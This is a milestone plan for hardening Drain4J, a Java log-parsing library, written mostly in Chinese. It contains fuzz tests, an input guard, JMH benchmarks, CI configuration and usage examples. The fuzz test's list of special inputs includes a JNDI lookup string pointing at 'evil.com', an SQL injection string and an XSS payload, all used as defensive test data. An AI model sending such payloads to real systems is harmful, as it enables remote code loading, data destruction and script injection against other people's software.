# Milestone 5: Hardening

## 目標

強化 Drain4J 的穩定性、安全性與效能，使其達到生產環境的品質標準。

---

## 5.1 Fuzz Testing

### 任務

- [ ] 建立模糊測試框架
- [ ] 測試異常輸入處理
- [ ] 測試邊界條件

### FuzzTest.java

```java
package com.cht.drain4j.fuzz;

import com.cht.drain4j.config.*;
import com.cht.drain4j.core.DrainEngine;
import com.cht.drain4j.mask.CapturingLogMasker;
import com.cht.drain4j.model.ParseResult;
import org.junit.jupiter.api.RepeatedTest;
import org.junit.jupiter.api.Test;

import java.util.*;
import java.util.concurrent.ThreadLocalRandom;

import static org.junit.jupiter.api.Assertions.*;

class FuzzTest {
    
    private static final int FUZZ_ITERATIONS = 10000;
    
    private final DrainEngine engine = createEngine();
    
    @RepeatedTest(100)
    void testRandomStrings() {
        String randomLog = generateRandomString(ThreadLocalRandom.current().nextInt(1, 1000));
        
        // 不應拋出異常
        assertDoesNotThrow(() -> {
            ParseResult result = engine.parse(randomLog);
            assertNotNull(result);
        });
    }
    
    @Test
    void testEmptyAndNull() {
        assertDoesNotThrow(() -> engine.parse(""));
        assertDoesNotThrow(() -> engine.parse("   "));
        assertDoesNotThrow(() -> engine.parse(null));
    }
    
    @Test
    void testVeryLongLines() {
        // 10KB 的行
        String longLine = "x".repeat(10_000);
        assertDoesNotThrow(() -> engine.parse(longLine));
        
        // 1MB 的行 (應該有保護機制)
        String veryLongLine = "x".repeat(1_000_000);
        assertDoesNotThrow(() -> engine.parse(veryLongLine));
    }
    
    @Test
    void testSpecialCharacters() {
        String[] specialInputs = {
            "\0\0\0",                    // null bytes
            "\n\r\t",                    // whitespace
            "日本語テスト",               // Unicode
            "emoji: 🎉🔥💻",             // emojis
            "${jndi:ldap://evil.com}",   // injection attempt
            "'; DROP TABLE logs; --",    // SQL injection
            "<script>alert(1)</script>", // XSS
            "\\x00\\x01\\x02",           // escape sequences
            "a" + "\u0000" + "b",        // embedded null
        };
        
        for (String input : specialInputs) {
            assertDoesNotThrow(() -> engine.parse(input), 
                "Failed on input: " + input);
        }
    }
    
    @Test
    void testManyUniqueLines() {
        // 測試大量不同的日誌行
        for (int i = 0; i < FUZZ_ITERATIONS; i++) {
            String log = "Unique log line number " + i + " with data " + UUID.randomUUID();
            assertDoesNotThrow(() -> engine.parse(log));
        }
        
        // 叢集數量應該是合理的
        assertTrue(engine.getClusterCount() < FUZZ_ITERATIONS / 10,
            "Too many clusters created: " + engine.getClusterCount());
    }
    
    @Test
    void testRepeatedParsing() {
        String log = "Connection from 192.168.1.1 port 8080";
        
        // 重複解析同一行
        for (int i = 0; i < 10000; i++) {
            ParseResult result = engine.parse(log);
            assertEquals(1, result.clusterId(), "Cluster ID should be stable");
        }
        
        assertEquals(1, engine.getClusterCount(), "Should only have one cluster");
    }
    
    @RepeatedTest(100)
    void testConcurrentParsing() throws Exception {
        int threads = 10;
        int logsPerThread = 1000;
        Thread[] workers = new Thread[threads];
        
        for (int t = 0; t < threads; t++) {
            final int threadId = t;
            workers[t] = new Thread(() -> {
                for (int i = 0; i < logsPerThread; i++) {
                    String log = "Thread " + threadId + " log " + i;
                    assertDoesNotThrow(() -> engine.parse(log));
                }
            });
        }
        
        for (Thread worker : workers) {
            worker.start();
        }
        for (Thread worker : workers) {
            worker.join();
        }
    }
    
    private String generateRandomString(int length) {
        StringBuilder sb = new StringBuilder(length);
        ThreadLocalRandom random = ThreadLocalRandom.current();
        for (int i = 0; i < length; i++) {
            sb.append((char) random.nextInt(32, 127));
        }
        return sb.toString();
    }
    
    private DrainEngine createEngine() {
        DrainConfig config = new DrainConfig(4, 100, 0.4, 1000, true);
        MaskConfig maskConfig = new MaskConfig("v1", "<", ">", List.of(
            new MaskRule("IP", "\\b\\d{1,3}\\.\\d{1,3}\\.\\d{1,3}\\.\\d{1,3}\\b"),
            new MaskRule("NUM", "\\b\\d+\\b")
        ));
        return new DrainEngine(config, new CapturingLogMasker(maskConfig), null);
    }
}
```

---

## 5.2 輸入驗證與防護

### InputGuard.java

```java
package com.cht.drain4j.internal;

/**
 * 輸入防護機制
 */
public class InputGuard {
    
    /** 預設最大行長度 (1MB) */
    public static final int DEFAULT_MAX_LINE_LENGTH = 1_000_000;
    
    /** 預設最大 token 數量 */
    public static final int DEFAULT_MAX_TOKENS = 10_000;
    
    private final int maxLineLength;
    private final int maxTokens;
    
    public InputGuard() {
        this(DEFAULT_MAX_LINE_LENGTH, DEFAULT_MAX_TOKENS);
    }
    
    public InputGuard(int maxLineLength, int maxTokens) {
        this.maxLineLength = maxLineLength;
        this.maxTokens = maxTokens;
    }
    
    /**
     * 驗證並清理輸入
     * @return 清理後的輸入，如果無效則回傳 null
     */
    public String sanitize(String input) {
        if (input == null) {
            return null;
        }
        
        // 移除 null bytes
        input = input.replace("\0", "");
        
        // 截斷過長的行
        if (input.length() > maxLineLength) {
            input = input.substring(0, maxLineLength);
        }
        
        return input;
    }
    
    /**
     * 檢查 token 數量是否超過限制
     */
    public boolean isTokenCountValid(int tokenCount) {
        return tokenCount <= maxTokens;
    }
    
    /**
     * 取得最大行長度
     */
    public int getMaxLineLength() {
        return maxLineLength;
    }
}
```

---

## 5.3 JMH 效能測試

### 設定 JMH

在 `pom.xml` 新增 JMH 依賴：

```xml
<dependency>
    <groupId>org.openjdk.jmh</groupId>
    <artifactId>jmh-core</artifactId>
    <version>1.37</version>
    <scope>test</scope>
</dependency>
<dependency>
    <groupId>org.openjdk.jmh</groupId>
    <artifactId>jmh-generator-annprocess</artifactId>
    <version>1.37</version>
    <scope>test</scope>
</dependency>
```

### DrainBenchmark.java

```java
package com.cht.drain4j.bench;

import com.cht.drain4j.config.*;
import com.cht.drain4j.core.DrainEngine;
import com.cht.drain4j.mask.CapturingLogMasker;

import org.openjdk.jmh.annotations.*;
import org.openjdk.jmh.infra.Blackhole;
import org.openjdk.jmh.runner.Runner;
import org.openjdk.jmh.runner.options.Options;
import org.openjdk.jmh.runner.options.OptionsBuilder;

import java.util.List;
import java.util.concurrent.TimeUnit;

@BenchmarkMode(Mode.Throughput)
@OutputTimeUnit(TimeUnit.SECONDS)
@State(Scope.Thread)
@Warmup(iterations = 3, time = 1)
@Measurement(iterations = 5, time = 1)
@Fork(1)
public class DrainBenchmark {
    
    private DrainEngine engine;
    private String[] sampleLogs;
    private int logIndex;
    
    @Param({"10", "50", "100"})
    private int maskRuleCount;
    
    @Setup(Level.Trial)
    public void setup() {
        // 建立不同數量的 mask 規則
        List<MaskRule> rules = new java.util.ArrayList<>();
        rules.add(new MaskRule("IP", "\\b\\d{1,3}\\.\\d{1,3}\\.\\d{1,3}\\.\\d{1,3}\\b"));
        rules.add(new MaskRule("UUID", "[a-fA-F0-9]{8}-[a-fA-F0-9]{4}-[a-fA-F0-9]{4}-[a-fA-F0-9]{4}-[a-fA-F0-9]{12}"));
        
        for (int i = 2; i < maskRuleCount; i++) {
            rules.add(new MaskRule("VAR" + i, "\\bvar" + i + "\\d+\\b"));
        }
        
        MaskConfig maskConfig = new MaskConfig("bench", "<", ">", rules);
        DrainConfig drainConfig = new DrainConfig(4, 100, 0.4, 10000, true);
        engine = new DrainEngine(drainConfig, new CapturingLogMasker(maskConfig), null);
        
        // 建立測試日誌
        sampleLogs = new String[1000];
        for (int i = 0; i < sampleLogs.length; i++) {
            sampleLogs[i] = generateSampleLog(i);
        }
        logIndex = 0;
    }
    
    @Benchmark
    public void parseSingleLog(Blackhole bh) {
        String log = sampleLogs[logIndex++ % sampleLogs.length];
        bh.consume(engine.parse(log));
    }
    
    @Benchmark
    public void parseBatch100(Blackhole bh) {
        for (int i = 0; i < 100; i++) {
            String log = sampleLogs[logIndex++ % sampleLogs.length];
            bh.consume(engine.parse(log));
        }
    }
    
    private String generateSampleLog(int seed) {
        return String.format(
            "2024-01-15 10:30:%02d.%03d INFO [thread-%d] Connection from 192.168.1.%d port %d - user %s session %s",
            seed % 60,
            seed % 1000,
            seed % 20,
            seed % 256,
            8000 + (seed % 100),
            "user" + (seed % 100),
            java.util.UUID.randomUUID()
        );
    }
    
    public static void main(String[] args) throws Exception {
        Options opt = new OptionsBuilder()
            .include(DrainBenchmark.class.getSimpleName())
            .build();
        new Runner(opt).run();
    }
}
```

### MaskBenchmark.java

```java
package com.cht.drain4j.bench;

import com.cht.drain4j.config.*;
import com.cht.drain4j.mask.*;

import org.openjdk.jmh.annotations.*;
import org.openjdk.jmh.infra.Blackhole;

import java.util.List;
import java.util.concurrent.TimeUnit;

@BenchmarkMode(Mode.Throughput)
@OutputTimeUnit(TimeUnit.SECONDS)
@State(Scope.Thread)
@Warmup(iterations = 3, time = 1)
@Measurement(iterations = 5, time = 1)
@Fork(1)
public class MaskBenchmark {
    
    private LogMasker simpleMasker;
    private CapturingLogMasker capturingMasker;
    private String[] testLines;
    private int lineIndex;
    
    @Setup(Level.Trial)
    public void setup() {
        MaskConfig config = new MaskConfig("bench", "<", ">", List.of(
            new MaskRule("IP", "\\b\\d{1,3}\\.\\d{1,3}\\.\\d{1,3}\\.\\d{1,3}\\b"),
            new MaskRule("UUID", "[a-fA-F0-9]{8}-[a-fA-F0-9]{4}-[a-fA-F0-9]{4}-[a-fA-F0-9]{4}-[a-fA-F0-9]{12}"),
            new MaskRule("NUM", "\\b\\d+\\b"),
            new MaskRule("HEX", "\\b0x[a-fA-F0-9]+\\b"),
            new MaskRule("EMAIL", "\\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\\.[A-Z|a-z]{2,}\\b")
        ));
        
        simpleMasker = new LogMasker(config);
        capturingMasker = new CapturingLogMasker(config);
        
        testLines = new String[] {
            "Connection from 192.168.1.100 port 8080 user admin@example.com",
            "Request ID: a1b2c3d4-e5f6-7890-abcd-ef1234567890 completed in 150ms",
            "Error at 0x7fff5fbff8c0: null pointer exception",
            "User 12345 logged in from 10.0.0.1 at 2024-01-15T10:30:00Z",
            "Processing order #98765 for customer user@domain.com"
        };
        lineIndex = 0;
    }
    
    @Benchmark
    public void maskSimple(Blackhole bh) {
        String line = testLines[lineIndex++ % testLines.length];
        bh.consume(simpleMasker.mask(line));
    }
    
    @Benchmark
    public void maskWithCapture(Blackhole bh) {
        String line = testLines[lineIndex++ % testLines.length];
        bh.consume(capturingMasker.maskWithCapture(line));
    }
}
```

---

## 5.4 記憶體效率優化

### 任務

- [ ] 分析記憶體使用模式
- [ ] 優化字串處理
- [ ] 實作物件池 (如有需要)

### 優化建議

#### 1. 避免不必要的字串分配

```java
// 不好：每次都建立新的 String
String[] tokens = line.split("\\s+");

// 較好：使用 Pattern 預編譯
private static final Pattern WHITESPACE = Pattern.compile("\\s+");
String[] tokens = WHITESPACE.split(line);
```

#### 2. 使用 StringBuilder 重用

```java
// ThreadLocal StringBuilder for reuse
private static final ThreadLocal<StringBuilder> BUILDER = 
    ThreadLocal.withInitial(() -> new StringBuilder(256));

public String process(String input) {
    StringBuilder sb = BUILDER.get();
    sb.setLength(0); // reset
    // ... use sb ...
    return sb.toString();
}
```

#### 3. Template Token 壓縮

```java
// 對於常見的 token，使用 intern 或字串池
public class TokenPool {
    private final Map<String, String> pool = new ConcurrentHashMap<>();
    
    public String intern(String token) {
        return pool.computeIfAbsent(token, k -> k);
    }
}
```

---

## 5.5 文件與範例

### 任務

- [ ] 撰寫 JavaDoc
- [ ] 建立使用範例
- [ ] 撰寫 README

### 範例程式

```java
// examples/BasicUsage.java
package examples;

import com.cht.drain4j.config.*;
import com.cht.drain4j.core.DrainEngine;
import com.cht.drain4j.mask.CapturingLogMasker;
import com.cht.drain4j.model.ParseResult;

import java.util.List;

public class BasicUsage {
    
    public static void main(String[] args) {
        // 1. 設定遮罩規則
        MaskConfig maskConfig = new MaskConfig(
            "v1",
            "<", ">",
            List.of(
                new MaskRule("IP", "\\b\\d{1,3}\\.\\d{1,3}\\.\\d{1,3}\\.\\d{1,3}\\b"),
                new MaskRule("NUM", "\\b\\d+\\b")
            )
        );
        
        // 2. 建立 Drain 引擎
        DrainConfig drainConfig = DrainConfig.defaults();
        DrainEngine engine = new DrainEngine(
            drainConfig,
            new CapturingLogMasker(maskConfig),
            null
        );
        
        // 3. 解析日誌
        String[] logs = {
            "Connection from 192.168.1.1 port 8080",
            "Connection from 10.0.0.1 port 443",
            "User login failed for admin",
            "User login failed for guest"
        };
        
        for (String log : logs) {
            ParseResult result = engine.parse(log);
            System.out.printf(
                "Log: %s%n  -> Cluster: %d, Template: %s, New: %b%n",
                log,
                result.clusterId(),
                result.template(),
                result.isNewCluster()
            );
        }
        
        System.out.println("\nTotal clusters: " + engine.getClusterCount());
    }
}
```

---

## 5.6 CI/CD 整合

### GitHub Actions 設定

```yaml
# .github/workflows/ci.yml
name: CI

on:
  push:
    branches: [ main ]
  pull_request:
    branches: [ main ]

jobs:
  build:
    runs-on: ubuntu-latest
    
    steps:
    - uses: actions/checkout@v4
    
    - name: Set up JDK 17
      uses: actions/setup-java@v4
      with:
        java-version: '17'
        distribution: 'temurin'
        cache: maven
    
    - name: Build with Maven
      run: mvn -B package --file pom.xml
    
    - name: Run tests
      run: mvn test
    
    - name: Run integration tests
      run: mvn verify -Pintegration-tests
    
    - name: Upload coverage to Codecov
      uses: codecov/codecov-action@v3

  benchmark:
    runs-on: ubuntu-latest
    needs: build
    if: github.event_name == 'push' && github.ref == 'refs/heads/main'
    
    steps:
    - uses: actions/checkout@v4
    
    - name: Set up JDK 17
      uses: actions/setup-java@v4
      with:
        java-version: '17'
        distribution: 'temurin'
    
    - name: Run benchmarks
      run: mvn exec:exec -Pbenchmark
    
    - name: Store benchmark result
      uses: benchmark-action/github-action-benchmark@v1
      with:
        tool: 'jmh'
        output-file-path: target/jmh-result.json
```

---

## 驗收標準

- [ ] Fuzz 測試通過，無崩潰或異常
- [ ] 輸入驗證正確處理邊界情況
- [ ] JMH 效能測試建立基準線
- [ ] 記憶體使用在合理範圍內
- [ ] 文件完整且範例可運行
- [ ] CI/CD 管道正常運作
- [ ] 所有測試覆蓋率 > 80%
